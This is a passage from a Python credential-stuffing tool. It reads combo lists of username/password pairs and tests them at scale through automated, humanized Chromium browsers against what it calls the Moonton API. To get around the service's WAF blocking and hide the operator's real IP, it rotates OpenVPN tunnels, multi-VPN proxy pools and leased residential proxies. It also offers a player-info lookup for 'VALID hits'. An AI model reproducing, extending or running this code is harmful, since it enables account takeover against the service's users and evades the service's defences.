                        vpn_api_url = (_raw_u if '://' in _raw_u else f'http://{_raw_u}').rstrip('/')
                        if not vpn_api_token:
                            _tok_def = _gw_env.get('UFASPROXY_TOKEN', '') or (
                                _gw_env.get('AGENT_TOKEN', '') if '/api/v1/agent/vpn' in urllib.parse.urlsplit(vpn_api_url).path.lower() else ''
                            )
                            vpn_api_token = ask("ufasproxy Bearer token", _tok_def).strip()
                        PROXY_ENABLED = True
                    else:
                        vpn_wait = True
                elif v_mode == "2":
                    vpn_wait = True
                elif ovpn_dirs:
                    while True:
                        print(f"  {c(CYAN)}OpenVPN folder list:{W}")
                        for idx_d, (lbl_d, path_d, cnt_d) in enumerate(ovpn_dirs, 1):
                            auth_tag = f" {c(GREEN)}auth✓{W}" if _has_ovpn_auth(path_d) else f" {c(GOLD)}(no auth.txt){W}"
                            print(f"    {c(WHITE)}[{idx_d}]{W} {lbl_d} {c(GRAY)}({cnt_d} .ovpn){W}{auth_tag}")
                        print(f"    {c(GRAY)}[0] Back to Manual VPN{W}")
                        sel = ask(f"Select VPN folder (0-{len(ovpn_dirs)} / path)", "1")
                        if sel == "0":
                            vpn_wait = True
                            break
                        if sel.isdigit() and 1 <= int(sel) <= len(ovpn_dirs):
                            ovpn_dir = ovpn_dirs[int(sel) - 1][1]
                            break
                        cand_d = _resolve_ovpn_dir_input(sel)
                        if _count_ovpn_files(cand_d) > 0:
                            ovpn_dir = cand_d
                            break
                        p_out(f"  {c(RED)}[!] Folder not found or contains no *.ovpn files: {sel}{W}")
                else:
                    p_out(f"  {c(GOLD)}[!] No *.ovpn folder yet in {shortpath(BASE)} -> enter folder path or leave empty for Manual VPN.{W}")
                    custom_d = ask(".ovpn folder (empty = Manual VPN)", "")
                    if custom_d:
                        cand_d = _resolve_ovpn_dir_input(custom_d)
                        if _count_ovpn_files(cand_d) > 0:
                            ovpn_dir = cand_d
                        else:
                            p_out(f"  {c(GOLD)}[!] No *.ovpn files in {custom_d} -> entering Manual VPN Mode.{W}")
                            vpn_wait = True
                    else:
                        vpn_wait = True
            if ovpn_dir:
                vpn_waf_threshold = max(8, min(16, workers))
                skip_ovpn_test = False
                _pool_sh = os.path.join(BASE, 'vpn_pool.sh')
                if os.name != 'nt' and os.path.isfile(_pool_sh) and not args.no_prompt:
                    if ask_yn("Multi-VPN proxy pool? (anti-pause, workers + 50% backup)", default='y'):
                        _sys_path = os.environ.get('PATH', '') + ':/usr/sbin:/sbin'
                        _miss = [b for b in ('openvpn', 'microsocks', 'iptables', 'ip', 'sysctl', 'flock') if not shutil.which(b, path=_sys_path)]
                        if hasattr(os, 'geteuid') and os.geteuid() != 0:
                            p_out(f"  {c(GOLD)}[!] Multi-VPN requires root/sudo -> continuing with single OpenVPN.{W}")
                        elif _miss:
                            p_out(f"  {c(GOLD)}[!] Multi-VPN requires {', '.join(_miss)} (apt-get install -y openvpn microsocks iptables procps util-linux) -> continuing with single OpenVPN.{W}")
                        else:
                            multi_vpn_slots = _calc_multi_vpn_slots(workers)
                            multi_vpn_dir = _resolve_ovpn_dir_input(ovpn_dir)
                            _avail_cfg = _count_ovpn_files(multi_vpn_dir)
                            if _avail_cfg > 0:
                                multi_vpn_slots = min(multi_vpn_slots, _avail_cfg)
                            multi_vpn_sh = _pool_sh
                            PROXY_ENABLED = True
                            PROXY_FILE = os.path.join(BASE, 'vpn_proxies.txt')
        if PROXY_ENABLED and not _induk_lookup_cfg()[0]:
            if ask_yn("Enable Induk lookup for VALID hits? (needs INDUK_URL + AGENT_TOKEN)", default='n'):
                _iu = ask("Induk URL (e.g. https://your-induk-host)", _gw_env.get('INDUK_URL', '')).strip().rstrip('/')
                if _iu:
                    _itok = ask("Agent token", _gw_env.get('AGENT_TOKEN', '')).strip()
                    os.environ['INDUK_URL'] = _iu
                    if _itok:
                        os.environ['AGENT_TOKEN'] = _itok

    NUM_CONTEXTS = workers

    # Load combos & apply per-input folder resume (output/<input_filename>/)
    if not os.path.isabs(combo_path):
        if os.path.exists(combo_path):
            combo_path = os.path.abspath(combo_path)
        elif os.path.exists(os.path.join(BASE, 'input', combo_path)):
            combo_path = os.path.join(BASE, 'input', combo_path)
        else:
            combo_path = os.path.join(BASE, combo_path)
    if not args.out:
        _stem = (re.sub(r'[^A-Za-z0-9._-]+', '_', os.path.splitext(os.path.basename(combo_path))[0]).strip('._-')[:64]) or 'default'
        OUTPUT_DIR = os.path.join(BASE, 'output', _stem)
    os.makedirs(OUTPUT_DIR, exist_ok=True)
    combos = load_combos(combo_path)
    done_accounts = load_done()
    queue = [x for x in combos if _norm_combo_key(x[0], x[1]) not in done_accounts]

    vpn_ip_init = 'unknown'
    try:
        vpn_coord = None if PROXY_ENABLED else VpnCoordinator(
            vpn_cmd=vpn_cmd, vpn_wait=vpn_wait, waf_threshold=vpn_waf_threshold,
            waf_cooldown=waf_cooldown, rotate_every=vpn_rotate_every,
            ip_check=vpn_ip_check, current_ip=vpn_ip_init,
            ovpn_dir=ovpn_dir, ovpn_auth=args.vpn_ovpn_auth,
            induk_host=args.induk_host,
        )
    except RuntimeError as ve:
        p_out(f"{c(RED)}[!] {ve}{W}")
        return
    if (not PROXY_ENABLED) and vpn_ip_check and not (vpn_coord and vpn_coord.ovpn_files):
        vpn_ip_init = await fetch_public_ip(timeout_s=4.5)
        vpn_coord.current_ip = vpn_ip_init

    _mode_str = (
        f"API Proxy (ufasproxy: {vpn_api_url})" if vpn_api_url else
        (f"Multi-VPN ({'worker+50% backup' if auto_workers else f'{multi_vpn_slots} tunnel'} -> {shortpath(PROXY_FILE)})" if multi_vpn_slots > 0 else shortpath(PROXY_FILE))
    ) if PROXY_ENABLED else (
        f"OpenVPN auto ({shortpath(vpn_coord.ovpn_dir)}: {len(vpn_coord.ovpn_files)} .ovpn)" if (vpn_coord and vpn_coord.ovpn_files) else (
            f"{vpn_coord.label()} (cmd)" if vpn_cmd else (f"{vpn_coord.label()} (manual-wait)" if vpn_wait else f"{vpn_coord.label()} (cooldown {int(waf_cooldown)}s)")
        )
    )
    _tabs_arg_pre = max(0, min(6, int(getattr(args, 'tabs', 0) or 0)))
    _eff_tabs_pre = _tabs_arg_pre if _tabs_arg_pre > 0 else (2 if TWO_TAB else 1)
    _w_cfg_str = (
        f"AUTO (real CPU/RAM benchmark, {'auto' if auto_two_tab else _eff_tabs_pre}-tab)"
        if auto_workers else
        f"{NUM_CONTEXTS} ctx x {_eff_tabs_pre} tab ({NUM_CONTEXTS * _eff_tabs_pre} streams)"
    )
    done_in_combo = len(combos) - len(queue)
    _print_box("CONFIGURATION", [
        f" {c(WHITE)}Platform:{W} {c(CYAN)}{_PLAT['tag']} ({_PLAT['arch']}){W}",
        f" {c(WHITE)}Queue   :{W} {c(GREEN)}{len(queue):,} accounts{W} {c(GRAY)}(tot:{len(combos):,}, done:{done_in_combo:,}){W}",
        f" {c(WHITE)}Workers :{W} {c(CYAN)}{_w_cfg_str}{W}",
        f" {c(WHITE)}Network :{W} {c(GOLD)}{_mode_str}{W}",
        f" {c(WHITE)}Output  :{W} {c(GRAY)}{shortpath(OUTPUT_DIR)}/{W}",
    ], bc=GRAY)

    _status_json_path = (args.status_json or '').strip()
    _is_manual_telemetry = not bool(_status_json_path)
    _ag_base = BASE
    if _is_manual_telemetry and os.path.isfile('/etc/ufasproxy-agent/env'):
        try:
            for _env_ln in open('/etc/ufasproxy-agent/env', encoding='utf-8', errors='ignore'):
                if _env_ln.startswith('WORK_DIR='):
                    _cand_wd = _env_ln.split('=', 1)[1].strip()
                    if _cand_wd and os.path.isdir(_cand_wd):
                        _ag_base = _cand_wd
                    break
        except OSError:
            pass
    _agent_state_dir = os.path.join(_ag_base, '.agent_state')
    _manual_job_path = os.path.join(_agent_state_dir, 'manual_job.json')
    if _is_manual_telemetry:
        _status_json_path = os.path.join(_agent_state_dir, 'manual_status.json')
    _rotate_trig_path = (args.rotate_trigger or '').strip()
    _last_heal_info: dict | None = None
    live_pool = None
    _remote_rotate_flag = [False]
    if hasattr(signal, 'SIGUSR1'):
        try:
            signal.signal(signal.SIGUSR1, lambda _s, _f: _remote_rotate_flag.__setitem__(0, True))
        except Exception:
            pass

    def _flush_status_json():
        if _status_json_path:
            try:
                _write_json_atomic(
                    _status_json_path,
                    _build_status_snapshot(
                        stats, _PERF, vpn_coord, _TOP_HITS, _LIVE_LOGS, _last_heal_info,
                        live_pool=live_pool, vpnpool_cfg=_VPNPOOL_CFG,
                    ),
                )
            except Exception:
                pass
    _STATUS_FLUSH_CB = _flush_status_json

    if not queue:
        stats['total'] = len(combos)
        stats['checked'] = done_in_combo
        stats['status'] = 'DONE'
        _flush_status_json()
        p_out(f"{c(GREEN)}[*] All accounts in the combo file have already been checked.{W}")
        return

    # Initialize DeviceManager (skip client-side devices/sockets when Induk server handles valid lookups or in proxy mode)
    dm = None
    if _induk_lookup_cfg()[0]:
        p_out(f"{c(GREEN)}[*] Player Info Lookup : SERVER (Induk){W}")
    elif PROXY_ENABLED:
        p_out(f"{c(GOLD)}[!] Player Info Lookup DISABLED in proxy mode (no INDUK_URL; refusing raw client TCP socket){W}")
    elif INFO_OK and DeviceManager:
        try:
            dev_file = DEVICES_FILE if os.path.exists(DEVICES_FILE) else os.path.join(PROJECT_ROOT, 'Base', 'devices.txt')
            dm = DeviceManager(dev_file)
            p_out(f"{c(GREEN)}[*] Player Info Lookup : ACTIVE ({len(dm.devices)} devices){W}")
        except Exception as e:
            p_out(f"{c(GOLD)}[!] DeviceManager init note: {e}{W}")
    elif INFO_IMPORT_ERR:
        p_out(f"{c(GOLD)}[!] Player Info Lookup DISABLED ({INFO_IMPORT_ERR}){W}")

    # Ensure only 1 instance of old_browser_vpn.py runs so browser & CPU resources do not collide
    _inst_lock = None
    aborted_on_errors = False
    interrupted = False
    work_finished = False
    stats['start'] = time.time()
    combo_q = _TrackQueue(refill_eof=(_BATCH_REFILL_CB is None))
    _refill_lock = asyncio.Lock()
    valid_lookup_q = asyncio.Queue()
    lookup_tasks: list[asyncio.Task] = []
    stats['lookup_pending'] = 0
    _pre_hb_task = None
    _hb_task = None
    _api_hb_task = None
    _hb_rot_task = None
    _refill_task = None
    p_out(f"{c(CYAN)}[*] Preparing browser engine...{W}")
    def _new_bstate():
        st = {'born_ctx': 0, 'born_chk': 0, 'force_recycle': False, 'active': 0, 'recycling': False, 'last_relaunch': 0.0, 'gate': asyncio.Event(), 'zero_evt': asyncio.Event()}
        st['gate'].set()
        st['zero_evt'].set()
        return st
    browser_slots = [{'browser': None, 'lock': asyncio.Lock(), 'state': _new_bstate()}]
    browser_state = browser_slots[0]['state']
    tasks = []

    async def ensure_browser_slot(slot_idx: int = 0, force_relaunch: bool = False, stale_browser=None):
        global _driver_pid, _pw_instance
        slot = browser_slots[slot_idx]
        async with slot['lock']:
            cur = slot['browser']
            if force_relaunch and cur is not None:
                # ponytail: exact pointer check when stale_browser given; cooldown fallback otherwise
                if stale_browser is not None:
                    if cur is not stale_browser:
                        force_relaunch = False
                elif time.monotonic() - slot['state']['last_relaunch'] < 8.0:
                    force_relaunch = False
            need = force_relaunch or (cur is None)
            if not need:
                try:
                    need = not cur.is_connected()
                except Exception:
                    need = True
            if need:
                if cur is not None:
                    if cur in _BROWSER_META:
                        await _close_cdp_browser(cur)
                    else:
                        meta_pid, meta_pw = _BROWSER_META.pop(cur, (None, None))
                        try:
                            await asyncio.wait_for(cur.close(), timeout=5.0)
                        except Exception:
                            pass
                        if meta_pid:
                            _cleanup_cdp_proc(meta_pid)
                            _kill_pid_tree(meta_pid)
                            _driver_pids.discard(meta_pid)
                            if _driver_pid == meta_pid:
                                _driver_pid = None
                        elif len(browser_slots) == 1:
                            _kill_driver_tree()
                        if meta_pw is not None:
                            try:
                                await asyncio.wait_for(meta_pw.stop(), timeout=3.0)
                            except Exception:
                                pass
                            if meta_pw in _pw_instances:
                                _pw_instances.remove(meta_pw)
                            if _pw_instance is meta_pw:
                                _pw_instance = None
                    slot['browser'] = None
                if force_relaunch:
                    await asyncio.sleep(1.5)
                nb = await launch_browser_smart(headless=HEADLESS, humanize=True)
                slot['browser'] = nb
                slot['state']['last_relaunch'] = time.monotonic()
            return slot['browser']

    async def ensure_browser(force_relaunch: bool = False, stale_browser=None):
        return await ensure_browser_slot(0, force_relaunch=force_relaunch, stale_browser=stale_browser)

    try:
        try:
            _inst_lock = _acquire_instance_lock()
        except RuntimeError as le:
            p_out(f"{c(RED)}[!] {le}{W}")
            return
        if _is_manual_telemetry:
            try:
                import secrets as _sec_m
                os.makedirs(_agent_state_dir, exist_ok=True)
                if os.path.isfile(_status_json_path):
                    os.remove(_status_json_path)
                stats['total'] = len(queue)
                _combo_stem = re.sub(r'[^A-Za-z0-9._-]+', '_', os.path.splitext(os.path.basename(combo_path))[0]).strip('._-')[:40]
                _write_json_atomic(_manual_job_path, {
                    'pid': os.getpid(),
                    'job_id': f"manual_{int(time.time())}_{_sec_m.token_hex(2)}",
                    'output_dir': OUTPUT_DIR,
                    'status_json': _status_json_path,
                    'combo_path': combo_path,
                    'combo_name': _combo_stem,
                    'manual': True,
                })
                _flush_status_json()
            except Exception:
                pass
        elif _status_json_path:
            stats['total'] = len(queue)
            stats['status'] = 'STARTING'
            _flush_status_json()
            async def _pre_hb_loop():
                while True:
                    await asyncio.sleep(3.0)
                    _flush_status_json()
            _pre_hb_task = asyncio.create_task(_pre_hb_loop())
        if vpn_coord and vpn_coord.ovpn_files:
            if not skip_ovpn_test:
                good_ovpns = await vpn_coord.probe_ovpns(use_cache=not bool(args.retest_ovpn))
                if not good_ovpns:
                    p_out(f"\n  {c(RED)}{BD}[!] All OpenVPN configs failed to reach Moonton API.{W}")
                    p_out(f"  {c(GRAY)}Execution aborted automatically to protect your real IP.{W}\n")
                    return
            if not await vpn_coord.start_initial_ovpn(stats):
                return
        if vpn_api_url:
            _VPNPOOL_CFG['api_url'] = vpn_api_url
        _init_resolver_rules = _build_proxy_host_resolver_rules() if PROXY_ENABLED else ''
        _skip_boot_probe = (not auto_workers) and _will_use_cdp_chrome()
        if not _will_use_cdp_chrome():
            _load_static_cache()
        _prune_stale_cache_dirs()
        if not _skip_boot_probe:
            await ensure_browser_slot(0)

        _q_cap = max(NUM_CONTEXTS, len(queue)) if _BATCH_REFILL_CB is not None else max(1, len(queue))
        spawn_w = min(NUM_CONTEXTS, _q_cap)
        start_w = spawn_w
        if auto_workers:
            p_out(f"{c(CYAN)}[*] Benchmarking VPS CPU speed & RAM capacity (auto worker)...{W}")
            _is_cdp_pw = _is_cdp_non_incognito_browser(browser_slots[0]['browser']) or _will_use_cdp_chrome()
            _bw, _b2t, _bhmax, _bmsg = await _benchmark_vps_capacity(browser_slots[0]['browser'], hw=hw_info, choose_two_tab=auto_two_tab, cdp_per_worker=_is_cdp_pw)
            start_w = min(_bw, _q_cap)
            spawn_w = min(_q_cap, max(start_w, _bhmax))
            NUM_CONTEXTS = workers = spawn_w
            if auto_two_tab:
                TWO_TAB = _b2t
            p_out(f"{c(GREEN)}[*] {_bmsg} ✓{W}")
        else:
            NUM_CONTEXTS = workers = spawn_w

        tabs_arg = max(0, min(6, int(getattr(args, 'tabs', 0) or 0)))
        tabs_per_ctx = tabs_arg if tabs_arg > 0 else (2 if TWO_TAB else 1)
        _ACTIVE_TABS = tabs_per_ctx
        if tabs_arg >= 2:
            TWO_TAB = True
        elif tabs_arg == 1:
            TWO_TAB = False
        if multi_vpn_slots > 0 and multi_vpn_sh:
            multi_vpn_slots = _calc_multi_vpn_slots(spawn_w)
            _avail_cfg = _count_ovpn_files(multi_vpn_dir)
            if _avail_cfg > 0:
                multi_vpn_slots = min(multi_vpn_slots, _avail_cfg)
            p_out(f"{c(CYAN)}[*] Starting {multi_vpn_slots} Multi-VPN tunnels ({shortpath(multi_vpn_dir)})...{W}")
            multi_vpn_started = True
            _VPNPOOL_CFG.update({'sh': multi_vpn_sh, 'started': True, 'out_file': PROXY_FILE})
            _vp_proc = await asyncio.create_subprocess_exec(
                'bash', multi_vpn_sh, 'start', multi_vpn_dir, str(multi_vpn_slots), PROXY_FILE,
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT,
                start_new_session=(os.name != 'nt'),
            )
            try:
                _vp_out, _ = await asyncio.wait_for(_vp_proc.communicate(), timeout=55.0)
            except asyncio.TimeoutError:
                _kill_pid_tree(_vp_proc.pid)
                p_out(f"{c(RED)}[!] Timeout starting Multi-VPN pool.{W}")
                return
            except BaseException:
                if _vp_proc.returncode is None:
                    _kill_pid_tree(_vp_proc.pid)
                raise
            for _vln in (_vp_out or b'').decode('utf-8', errors='ignore').splitlines():
                if _vln.strip():
                    p_out(f"  {c(GRAY)}{_vln}{W}")
            if _vp_proc.returncode != 0:
                p_out(f"{c(RED)}[!] Multi-VPN failed to start -> check nesting=1 / auth.txt / .ovpn.{W}")
                return
        if vpn_api_url:
            need_slots = _calc_gw_lease_slots(spawn_w)
            lease_timeout = max(195.0, need_slots * 8.0)
            _lease_client = (os.environ.get('INDUK_VPS_ID') or socket.gethostname())[:32]
            _replace_client = bool(os.environ.get('INDUK_VPS_ID'))
            p_out(f"{c(CYAN)}[*] Leasing {need_slots} VPN slots from ufasproxy ({vpn_api_url})...{W}")
            async def _lease_with_retry(slot_cnt: int, req_tmo: float, allow_partial: bool = False) -> tuple[int, dict]:
                last_exc: Exception | None = None
                req_body = {'count': slot_cnt, 'ttl_s': 420, 'client': _lease_client, 'replace_client': _replace_client}
                if allow_partial:
                    req_body['allow_partial'] = True
                for _la in range(3):
                    try:
                        sc, rdata = await _gw_api_call(
                            vpn_api_url, vpn_api_token, 'POST', '/lease',
                            req_body,
                            timeout_s=req_tmo,
                        )
                        if sc >= 500 and _la < 2:
                            await asyncio.sleep(3.0)
                            continue
                        return sc, rdata
                    except Exception as lexc:
                        last_exc = lexc
                        if _la < 2:
                            dbg(f"gw lease attempt {_la+1}/3 failed: {lexc}")
                            await asyncio.sleep(3.0)
                raise last_exc
            try:
                st_l, res_l = await _lease_with_retry(need_slots, lease_timeout)
                if st_l == 409 and need_slots > 1:
                    st_s, res_s = await _gw_api_call(vpn_api_url, vpn_api_token, 'GET', '/status', None, timeout_s=8.0)
                    if st_s == 200 and isinstance(res_s, dict):
                        avail_slots = int(res_s.get('max_slots', 0)) - int(res_s.get('active_slots', 0))
                        if 1 <= avail_slots < need_slots:
                            need_slots = avail_slots
                            spawn_w = max(1, min(spawn_w, avail_slots))
                            workers = spawn_w
                            NUM_CONTEXTS = workers
                            start_w = min(start_w, spawn_w)
                            lease_timeout = max(195.0, need_slots * 8.0)
                            p_out(f"{c(GOLD)}[*] Gateway slots remaining: {avail_slots} -> adjusting to {spawn_w} workers & {need_slots} slots...{W}")
                            st_l, res_l = await _lease_with_retry(need_slots, lease_timeout, allow_partial=True)
            except Exception as e_l:
                p_out(f"{c(RED)}[!] Failed to contact ufasproxy ({vpn_api_url}): {e_l}{W}")
                _VPNPOOL_CFG['api_lease_dead'] = True
                aborted_on_errors = True
                return
            if st_l != 200 or not isinstance(res_l, dict) or not res_l.get('lease_id') or not res_l.get('proxies'):
                err_l = (res_l.get('error') or res_l.get('detail') or f'HTTP {st_l}') if isinstance(res_l, dict) else f'HTTP {st_l}'
                hint_l = " (slots full / capacity exhausted)" if st_l == 409 else ""
                p_out(f"{c(RED)}[!] ufasproxy lease failed ({st_l}): {err_l}{hint_l}{W}")
                if _handle_broker_response_signal(st_l, res_l if isinstance(res_l, dict) else None, source='lease') == 'quota_exceeded':
                    aborted_on_errors = True
                elif st_l not in (401, 403):
                    _VPNPOOL_CFG['api_lease_dead'] = True
                    aborted_on_errors = True
                return
            api_lease_id = str(res_l['lease_id'])
            leased_raw = [str(x).strip() for x in res_l['proxies'] if str(x).strip()]
            leased_raw, slot_modes, lease_mode = await _apply_lease_metering(leased_raw, res_l)
            _LEASED_PROXIES_MEM[:] = leased_raw
            _proxy_map = {}
            for _ru in leased_raw:
                _pu = parse_proxy(_ru)
                if _pu:
                    _proxy_map[(_pu.get('server', ''), _pu.get('username') or '')] = _ru
            _VPNPOOL_CFG.update({
                'api_url': vpn_api_url,
                'api_token': vpn_api_token,
                'api_lease_id': api_lease_id,
                'lease_mode': lease_mode,
                'slot_modes': slot_modes,
                'proxy_urls': _proxy_map,
                'dead_proxies': set(),
                'dead_until': {},
                'rot_503': {},
                'rot_502': {},
                'rot_waf_blk': {},
            })
            if PROXY_ENABLED and browser_slots[0]['browser'] is not None and _build_proxy_host_resolver_rules() != _init_resolver_rules and not _is_cdp_non_incognito_browser(browser_slots[0]['browser']):
                await ensure_browser_slot(0, force_relaunch=True, stale_browser=browser_slots[0]['browser'])
            _di_cnt = sum(1 for _sm in slot_modes if _sm == 'dataimpulse')
            _vpn_cnt = len(slot_modes) - _di_cnt
            _mode_tag_l = (
                f"hybrid ({_vpn_cnt} VPN + {_di_cnt} DI metered)" if (_di_cnt and _vpn_cnt)
                else ("DataImpulse metered" if _di_cnt else "MT-verified")
            )
            p_out(f"{c(GREEN)}[*] Lease {api_lease_id[:8]}.. active ({len(leased_raw)} {_mode_tag_l} proxies) ✓{W}")

            live_pool = None

            async def _api_heartbeat_loop():
                _hb_ok_wait = 30.0 if _METER_PROXY is not None else 45.0
                _hb_wait = _hb_ok_wait
                while _VPNPOOL_CFG.get('api_lease_id') == api_lease_id and not _VPNPOOL_CFG.get('api_lease_dead'):
                    await asyncio.sleep(_hb_wait)
                    if _VPNPOOL_CFG.get('api_lease_id') != api_lease_id or _VPNPOOL_CFG.get('api_lease_dead'):
                        break
                    _hb_wait = 10.0
                    _td_hb = None
                    try:
                        _hb_body = {'lease_id': api_lease_id}
                        _td_hb = _attach_meter_traffic(_hb_body)
                        hc, hres = await _gw_api_call(
                            vpn_api_url, vpn_api_token, 'POST', '/heartbeat',
                            _hb_body, timeout_s=10.0,
                        )
                        if hc not in (200, 403, 404):
                            _rollback_meter_traffic(_td_hb)
                        _sig_hb = _handle_broker_response_signal(hc, hres if isinstance(hres, dict) else None, source='heartbeat')
                        if _sig_hb in ('quota_exceeded', 'promote_to_vpn'):
                            break
                        if hc == 200:
                            _sync_vpnpool_heartbeat(hres if isinstance(hres, dict) else None, live_pool=live_pool)
                            _hb_wait = min(_hb_ok_wait, 15.0) if _VPNPOOL_CFG.get('dead_proxies') else _hb_ok_wait
                        elif hc in (401, 403, 404):
                            _VPNPOOL_CFG['api_lease_id'] = ''
                            _VPNPOOL_CFG['api_lease_dead'] = True
                            hb_msg = (hres.get('error') or hres.get('detail') or '') if isinstance(hres, dict) else ''
                            _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}ufasproxy lease {api_lease_id[:8]} expired/revoked ({hc}){W}")
                            dbg(f"ufasproxy heartbeat {hc} (lease {api_lease_id[:8]} closed): {hb_msg}")
                            break
                        else:
                            hb_err = (hres.get('error') or hres.get('detail') or '') if isinstance(hres, dict) else ''
                            dbg(f"ufasproxy heartbeat HTTP {hc}: {hb_err}")
                    except asyncio.CancelledError:
                        _rollback_meter_traffic(_td_hb)
                        raise
                    except Exception as he:
                        _rollback_meter_traffic(_td_hb)
                        dbg(f"ufasproxy heartbeat err: {he}")
            _api_hb_task = asyncio.create_task(_api_heartbeat_loop())
        if vpn_coord and vpn_coord.ovpn_files:
            vpn_coord.waf_threshold = max(vpn_coord.waf_threshold, min(16, max(8, start_w)))

        req_browsers = max(0, min(8, int(getattr(args, 'browsers', 0) or 0)))
        num_browsers = req_browsers if req_browsers > 0 else _calc_browser_count(
            spawn_w, hw_info.get('avail_mb', 0.0), bool(hw_info.get('no_swap', False))
        )
        num_browsers = max(1, min(num_browsers, spawn_w))
        if _PLAT['is_termux_native']:
            num_browsers = 1
        while len(browser_slots) < num_browsers:
            browser_slots.append({'browser': None, 'lock': asyncio.Lock(), 'state': _new_bstate()})
        cdp_per_worker = (not (0 < req_browsers < spawn_w)) and (_skip_boot_probe or _is_cdp_non_incognito_browser(browser_slots[0]['browser']))
        async def _launch_extra_browsers():
            nonlocal num_browsers
            if cdp_per_worker:
                return
            start_si = 0 if browser_slots[0]['browser'] is None else 1
            if start_si == 0 or num_browsers > 1:
                extra_res = await asyncio.gather(*(ensure_browser_slot(si) for si in range(start_si, num_browsers)), return_exceptions=True)
                ok_slots = ([] if start_si == 0 else [browser_slots[0]]) + [
                    browser_slots[start_si + idx]
                    for idx, r in enumerate(extra_res)
                    if not isinstance(r, BaseException) and r is not None
                ]
                if ok_slots:
                    browser_slots[:] = ok_slots
                    num_browsers = len(browser_slots)
                p_out(f"{c(GREEN)}[*] Sharded browser pool : {num_browsers} Chromium processes x {tabs_per_ctx}-tab ✓{W}")

        async def _rank_and_assign_proxies():
            nonlocal live_pool
            raw_p = list(_LEASED_PROXIES_MEM) if vpn_api_url else load_proxies(PROXY_FILE)
            if not raw_p:
                _empty_msg = (
                    "ufasproxy gateway returned no active proxies"
                    if vpn_api_url else f"Proxy file empty or not found: {PROXY_FILE}"
                )
                p_out(f"\n  {c(RED)}{BD}[!] {_empty_msg}{W}")
                p_out(f"  {c(GRAY)}Execution aborted automatically to protect your real IP.{W}\n")
                return False
            if vpn_api_url and _METER_PROXY is not None:
                vpn_raw = [rp for rp in raw_p if not _is_metered_slot_url(rp)]
                di_raw = [rp for rp in raw_p if _is_metered_slot_url(rp)]
                vpn_good = []
                if vpn_raw:
                    p_out(f"{c(CYAN)}[*] Ranking {len(vpn_raw)} VPN gateway proxies by Moonton RTT...{W}")
                    v_ranked = await test_proxies(vpn_raw, concurrency=20, timeout_s=8.0, max_ping_ms=7500)
                    if v_ranked:
                        seen_vp = {rp for rp, _ in v_ranked}
                        v_extra = []
                        for rp in vpn_raw:
                            if rp not in seen_vp:
                                parsed_p = parse_proxy(rp)
                                if parsed_p:
                                    v_extra.append((rp, parsed_p))
                                    _maybe_rotate_vpnpool_slot(parsed_p)
                        vpn_good = list(v_ranked) + v_extra
                    else:
                        vpn_good = list(await test_proxies(vpn_raw, concurrency=16, timeout_s=8, max_ping_ms=8000, allow_waf_fallback=True))
                di_good = []
                if di_raw:
                    # Save DataImpulse quota on startup: probe 1 metered slot at a time (up to 3 fallbacks on >10s exit nodes)
                    p_out(f"{c(CYAN)}[*] Verifying DataImpulse metered proxy (1 lightweight probe)...{W}")
                    for _di_cand in di_raw[:min(3, len(di_raw))]:
                        ranked = await test_proxies([_di_cand], concurrency=1, timeout_s=10.0, max_ping_ms=10000, allow_waf_fallback=True)
                        if ranked:
                            di_good = [(rp, parse_proxy(rp)) for rp in di_raw if parse_proxy(rp)]
                            break
                fast_cap = vpn_good + di_good
                if fast_cap:
                    if vpn_good and di_good:
                        p_out(f"{c(GREEN)}[*] Hybrid pool active ({len(vpn_good)} VPN direct + {len(di_good)} DI metered, exact TCP meter ON) ✓{W}")
                    elif di_good:
                        p_out(f"{c(GREEN)}[*] DataImpulse metered pool active ({len(di_good)} slots, exact TCP meter ON) ✓{W}")
                    else:
                        p_out(f"{c(GREEN)}[*] Using {len(vpn_good)} VPN gateway proxies ✓{W}")
            elif vpn_api_url and not getattr(args, 'retest_proxies', False):
                # Quick latency sort (7.5s cap matching Gateway probe) ranks fastest first; rotate slow/405 slots in background instead of shrinking pool
                p_out(f"{c(CYAN)}[*] Ranking {len(raw_p)} gateway proxies by Moonton RTT...{W}")
                ranked = await test_proxies(raw_p, concurrency=20, timeout_s=8.0, max_ping_ms=7500)
                if ranked:
                    seen_rp = {rp for rp, _ in ranked}
                    extra_proxies = []
                    for rp in raw_p:
                        if rp not in seen_rp:
                            parsed_p = parse_proxy(rp)
                            if parsed_p:
                                extra_proxies.append((rp, parsed_p))
                                _maybe_rotate_vpnpool_slot(parsed_p)
                    good_proxies = list(ranked) + extra_proxies
                else:
                    ranked = await test_proxies(raw_p, concurrency=16, timeout_s=8, max_ping_ms=8000, allow_waf_fallback=True)
                    good_proxies = list(ranked)
                fast_cap = good_proxies[:max(45, NUM_CONTEXTS * 3)] if good_proxies else []
                if fast_cap:
                    p_out(f"{c(GREEN)}[*] Using {len(fast_cap)} gateway proxies ({len(ranked)} <7.5s) ✓{W}")
            else:
                p_out(f"{c(CYAN)}[*] Testing proxy ping against Moonton API ({len(raw_p)} proxies)...{W}")
                good_proxies = await test_proxies(raw_p, concurrency=16, timeout_s=(8 if vpn_api_url else 0), max_ping_ms=(8000 if vpn_api_url else 0))
                fast_cap = good_proxies[:max(45, NUM_CONTEXTS * 3)] if good_proxies else []
                if good_proxies:
                    p_out(f"{c(GREEN)}[*] {len(good_proxies)} working proxies, using {len(fast_cap)} fastest ✓{W}")
            if fast_cap:
                live_pool = [p[1] for p in fast_cap]
                for i in range(NUM_CONTEXTS):
                    proxy_assignments[i] = fast_cap[i % len(fast_cap)][1]
                return True
            p_out(f"\n  {c(RED)}{BD}[!] All proxy tests failed.{W}")
            _fail_hint = (
                "ufasproxy gateway unreachable or all proxies failed MT API probe."
                if vpn_api_url else
                "DataImpulse quota exhausted (407 TRAFFIC_EXHAUSTED) or proxies offline."
            )
            p_out(f"  {c(GOLD)}Reason: {_fail_hint}{W}")
            p_out(f"  {c(GRAY)}Execution aborted automatically to protect your real IP.{W}\n")
            return False

        # Proxy testing & multi-browser launch run concurrently in proxy mode
        proxy_assignments = [None] * NUM_CONTEXTS
        if not vpn_api_url:
            live_pool = None
        if PROXY_ENABLED:
            _, _px_ok = await asyncio.gather(_launch_extra_browsers(), _rank_and_assign_proxies())
            if not _px_ok:
                if vpn_api_url:
                    _VPNPOOL_CFG['api_lease_dead'] = True
                    aborted_on_errors = True
                return
        else:
            await _launch_extra_browsers()

        if cdp_per_worker and browser_slots[0]['browser'] is not None:
            # Startup probe browser was launched unproxied; release it cleanly so each worker launches proxy-bound non-incognito Chrome.
